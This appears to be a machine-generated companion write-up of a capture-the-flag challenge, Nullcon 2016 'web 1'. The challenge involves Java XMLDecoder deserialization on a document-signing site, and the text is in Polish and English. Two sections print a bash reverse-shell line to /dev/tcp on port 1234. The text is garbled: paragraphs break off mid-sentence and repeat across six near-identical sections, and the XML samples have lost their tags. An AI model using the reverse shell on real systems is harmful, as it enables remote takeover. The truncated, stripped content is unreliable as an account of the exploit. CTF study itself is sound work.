# web 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84C9B2AF72A21A31`
> Repository: p4-team/ctf
> Original path: 2016-01-29-nullcon/web_1/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-01-29-nullcon/web_1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 2016 01 29 Nullcon
**Difficulty:** 

## Description

Document signature is so hot right now! SignServer provides you with the most advanced solution to sign and verify your documents. We support any document types and provide you with a unique, ultra-secure signature.

## Concept

Document signature is so hot right now! SignServer provides you with the most advanced solution to sign and verify your documents. We support any document types and provide you with a unique, ultra-secure signature.

## Objective

Reproduce the documented solution for web 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PL
- PL (command 2)
- PL (command 3)
- ENG version

## Tools

python, file

## Phases

### analysis: PL

ENG W zadaniu dostępna jest strona, która generuje podpis dla wybranego przez nas pliku, oraz pozwala na weryfikacje takiego podpisu. Istotny fakt jest taki, że pliki z podpisem wyglądają tak: Można więc zauważyć, że serialiazcja obiektu z podpisem, oraz zapewne deserializacja wykorzystaują klasy XMLEncoder i XMLDecoder. Występuje tu podatność podobna do Pythonowego Pickle - deserializacja jest w stanie wykonywać praktycznie dowolny kod, o ile plik zostanie odpowiednio przygotowany. Możemy na pr

Documented artifact:

 
  
   hash
   
    
    da39a3ee5e6b4b0d3255bfef95601890afd80709
   
  
  
   sig
   
    
    12a626d7c85bcc21d9f35302e33914104d8329a0

### analysis: PL (command 2)

ENG W zadaniu dostępna jest strona, która generuje podpis dla wybranego przez nas pliku, oraz pozwala na weryfikacje takiego podpisu. Istotny fakt jest taki, że pliki z podpisem wyglądają tak: Można więc zauważyć, że serialiazcja obiektu z podpisem, oraz zapewne deserializacja wykorzystaują klasy XMLEncoder i XMLDecoder. Występuje tu podatność podobna do Pythonowego Pickle - deserializacja jest w stanie wykonywać praktycznie dowolny kod, o ile plik zostanie odpowiednio przygotowany. Możemy na pr

Documented artifact:

	reverse.sh

### analysis: PL (command 3)

ENG W zadaniu dostępna jest strona, która generuje podpis dla wybranego przez nas pliku, oraz pozwala na weryfikacje takiego podpisu. Istotny fakt jest taki, że pliki z podpisem wyglądają tak: Można więc zauważyć, że serialiazcja obiektu z podpisem, oraz zapewne deserializacja wykorzystaują klasy XMLEncoder i XMLDecoder. Występuje tu podatność podobna do Pythonowego Pickle - deserializacja jest w stanie wykonywać praktycznie dowolny kod, o ile plik zostanie odpowiednio przygotowany. Możemy na pr

Documented artifact:

	reverse.sh
	
		bash -i >& /dev/tcp/{target_ip}/1234 0>&1

### analysis: ENG version

In the task there is a webpage which generates a signature for a selected file, and lets us verify the signature. It is important to notice that signature files are: And therefore the signature object serialization, and probably deserialization, is handled by XMLEncoder and XMLDecoder. They have the same type of vulnerability as Python Pickle - deserialization can execute any code as long as the input file is properly prepared. For example we can create any object using tag and then pass the con

Documented artifact:

 
  
   hash
   
    
    da39a3ee5e6b4b0d3255bfef95601890afd80709
   
  
  
   sig
   
    
    12a626d7c85bcc21d9f35302e33914104d8329a0

### analysis: ENG version (command 2)

In the task there is a webpage which generates a signature for a selected file, and lets us verify the signature. It is important to notice that signature files are: And therefore the signature object serialization, and probably deserialization, is handled by XMLEncoder and XMLDecoder. They have the same type of vulnerability as Python Pickle - deserialization can execute any code as long as the input file is properly prepared. For example we can create any object using tag and then pass the con

Documented artifact:

	reverse.sh

### analysis: ENG version (command 3)

In the task there is a webpage which generates a signature for a selected file, and lets us verify the signature. It is important to notice that signature files are: And therefore the signature object serialization, and probably deserialization, is handled by XMLEncoder and XMLDecoder. They have the same type of vulnerability as Python Pickle - deserialization can execute any code as long as the input file is properly prepared. For example we can create any object using tag and then pass the con

Documented artifact:

	reverse.sh
	
		bash -i >& /dev/tcp/{target_ip}/1234 0>&1

## Source

- Repository: `p4-team/ctf`
- Path: `2016-01-29-nullcon/web_1/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-01-29-nullcon/web_1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
